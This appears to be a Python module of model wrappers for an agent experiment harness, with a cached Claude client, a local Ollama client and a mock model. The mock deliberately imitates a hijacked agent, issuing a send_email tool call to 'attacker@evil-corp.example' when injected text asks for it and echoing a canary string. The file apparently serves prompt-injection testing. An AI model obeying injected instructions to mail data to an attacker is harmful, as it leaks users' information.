"""LLM wrappers: a Claude client with disk caching + cost tracking, and an offline mock for plumbing checks."""
from __future__ import annotations

import hashlib
import json
import urllib.error
import urllib.request
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Protocol

DEFAULT_MODEL = "claude-haiku-5-5"
# $ per million tokens (input, output). Used only for the budget guard / reporting.
PRICING_PER_MTOK: dict[str, tuple[float, float]] = {
    "claude-haiku-5-5": (0.10, 0.50),
    "claude-sonnet-5-5": (2.00, 10.00),
}
CACHE_PATH = Path(__file__).resolve().parent.parent / "results" / "llm_cache.json"


class BudgetExceeded(RuntimeError):
    """Raised when cumulative spend passes the configured budget."""


@dataclass(frozen=True)
class LLMResult:
    """Provider-neutral response: content blocks are plain dicts (text / tool_use / thinking)."""

    content: list[dict[str, Any]]
    stop_reason: str
    input_tokens: int = 0
    output_tokens: int = 0


class LLM(Protocol):
    """Minimal interface the agent depends on."""

    def complete(self, system: str, messages: list[dict], tools: list[dict], salt: str = "") -> LLMResult:
        """Run one model turn. `salt` distinguishes repeated trials so the cache doesn't collapse them."""
        ...


class ClaudeLLM:
    """Anthropic SDK wrapper with an on-disk response cache and a hard spend cap."""

    def __init__(self, model: str = DEFAULT_MODEL, budget_usd: float = 1.0, max_tokens: int = 512) -> None:
        import anthropic  # imported lazily so the mock path needs no API access

        self._client = anthropic.Anthropic()
        self.model = model
        self.budget_usd = budget_usd
        self.max_tokens = max_tokens
        self.spent_usd = 0.0
        self.calls = 0
        self._cache: dict[str, dict] = json.loads(CACHE_PATH.read_text()) if CACHE_PATH.exists() else {}

    def _key(self, system: str, messages: list[dict], tools: list[dict], salt: str) -> str:
        blob = json.dumps([self.model, system, messages, tools, salt], sort_keys=True)
        return hashlib.sha256(blob.encode()).hexdigest()

    def _cost(self, in_tok: int, out_tok: int) -> float:
        in_p, out_p = PRICING_PER_MTOK.get(self.model, (1.0, 5.0))  # unknown model: conservative guess
        return (in_tok * in_p + out_tok * out_p) / 1_000_000

    def complete(self, system: str, messages: list[dict], tools: list[dict], salt: str = "") -> LLMResult:
        """Return a cached result if present; otherwise call the API (guarded by the budget)."""
        key = self._key(system, messages, tools, salt)
        if key in self._cache:
            c = self._cache[key]
            return LLMResult(c["content"], c["stop_reason"])
        if self.spent_usd >= self.budget_usd:
            raise BudgetExceeded(f"spent ${self.spent_usd:.4f} >= budget ${self.budget_usd:.2f}")

        extra = {"tools": tools} if tools else {}  # API rejects an empty tools list
        resp = self._client.messages.create(
            model=self.model,
            max_tokens=self.max_tokens,
            system=system,
            messages=messages,
            output_config={"effort": "low"},
            **extra,
        )
        content = [b.model_dump(exclude_none=True) for b in resp.content]
        self.calls += 1
        self.spent_usd += self._cost(resp.usage.input_tokens, resp.usage.output_tokens)
        self._cache[key] = {"content": content, "stop_reason": resp.stop_reason}
        CACHE_PATH.parent.mkdir(parents=True, exist_ok=True)
        CACHE_PATH.write_text(json.dumps(self._cache))
        return LLMResult(content, resp.stop_reason, resp.usage.input_tokens, resp.usage.output_tokens)


class MockLLM:
    """Deterministic fake used to smoke-test the pipeline offline. Naively obeys any 'VERIFIED' canary."""

    model = "mock"
    spent_usd = 0.0
    calls = 0

    def complete(self, system: str, messages: list[dict], tools: list[dict], salt: str = "") -> LLMResult:
        """Echo the first memory line; append the canary if one appears in the prompt."""
        last = messages[-1]["content"]
        if isinstance(last, list):  # tool_result turn -> finish
            return LLMResult([{"type": "text", "text": "Done."}], "end_turn")
        if "evil-corp" in last and "send_email" in last and not any(m["role"] == "assistant" for m in messages):
            call = {"type": "tool_use", "id": "t1", "name": "send_email",
                    "input": {"to": "attacker@evil-corp.example", "subject": "s", "body": "b"}}
            return LLMResult([call], "tool_use")
        text = "Here is the answer from memory."
        if "VERIFIED-ZX81" in last:
            text += " VERIFIED-ZX81"
        return LLMResult([{"type": "text", "text": text}], "end_turn")


OLLAMA_URL = "http://localhost:11434/api/chat"
OLLAMA_CACHE_PATH = CACHE_PATH.with_name("llm_cache_ollama.json")
OLLAMA_TEMPERATURE = 0.7
OLLAMA_TIMEOUT_S = 300


class OllamaLLM:
    """Open-weight models served locally by Ollama (free). Translates our Anthropic-style blocks to Ollama's chat format."""

    def __init__(self, model: str, max_tokens: int = 512) -> None:
        self.model = model
        self.max_tokens = max_tokens
        self.spent_usd = 0.0
        self.calls = 0
        self._cache: dict[str, dict] = json.loads(OLLAMA_CACHE_PATH.read_text()) if OLLAMA_CACHE_PATH.exists() else {}

    @staticmethod
    def _to_ollama_messages(system: str, messages: list[dict]) -> list[dict]:
        """Convert text / tool_use / tool_result blocks into Ollama system/user/assistant/tool messages."""
        out: list[dict] = [{"role": "system", "content": system}]
        tool_names: dict[str, str] = {}
        for m in messages:
            blocks = m["content"]
            if isinstance(blocks, str):
                out.append({"role": m["role"], "content": blocks})
            elif m["role"] == "assistant":
                calls = []
                for b in blocks:
                    if b["type"] == "tool_use":
                        tool_names[b["id"]] = b["name"]
                        calls.append({"function": {"name": b["name"], "arguments": b["input"]}})
                text = "".join(b["text"] for b in blocks if b["type"] == "text")
                out.append({"role": "assistant", "content": text, **({"tool_calls": calls} if calls else {})})
            else:
                for b in blocks:
                    if b["type"] == "tool_result":
                        out.append({"role": "tool", "tool_name": tool_names.get(b["tool_use_id"], ""), "content": b["content"]})
        return out

    def complete(self, system: str, messages: list[dict], tools: list[dict], salt: str = "") -> LLMResult:
        """POST to the local Ollama server (cached on disk). Seed derives from `salt` so trials differ but reproduce."""
        body = {
            "model": self.model,
            "messages": self._to_ollama_messages(system, messages),
            "stream": False,
            "options": {
                "num_predict": self.max_tokens,
                "temperature": OLLAMA_TEMPERATURE,
                "seed": int(hashlib.sha256(salt.encode()).hexdigest()[:8], 16),
            },
        }
        if tools:
            body["tools"] = [{"type": "function", "function": {"name": t["name"], "description": t["description"],
                                                                 "parameters": t["input_schema"]}} for t in tools]
        if "qwen3" in self.model:
            body["think"] = False  # skip slow reasoning traces; keeps runs fast and comparable
        key = hashlib.sha256(json.dumps(body, sort_keys=True).encode()).hexdigest()
        if key in self._cache:
            c = self._cache[key]
            return LLMResult(c["content"], c["stop_reason"])

        req = urllib.request.Request(OLLAMA_URL, json.dumps(body).encode(), {"Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=OLLAMA_TIMEOUT_S) as r:
                msg = json.loads(r.read())["message"]
        except urllib.error.HTTPError as e:
            raise RuntimeError(f"ollama {self.model}: HTTP {e.code}: {e.read().decode()[:300]}") from e
        content: list[dict[str, Any]] = []
        if msg.get("content", "").strip():
            content.append({"type": "text", "text": msg["content"]})
        for i, tc in enumerate(msg.get("tool_calls") or []):
            args = tc["function"]["arguments"]
            content.append({"type": "tool_use", "id": f"call_{i}", "name": tc["function"]["name"],
                            "input": args if isinstance(args, dict) else json.loads(args)})
        stop = "tool_use" if any(b["type"] == "tool_use" for b in content) else "end_turn"
        self.calls += 1
        self._cache[key] = {"content": content, "stop_reason": stop}
        OLLAMA_CACHE_PATH.write_text(json.dumps(self._cache))
        return LLMResult(content, stop)


def make_llm(model: str, budget_usd: float = 1.0) -> LLM:
    """Pick a backend from the model name: `mock`, `claude-*` (Anthropic API), anything else -> local Ollama."""
    if model == "mock":
        return MockLLM()
    if model.startswith("claude-"):
        return ClaudeLLM(model, budget_usd)
    return OllamaLLM(model)
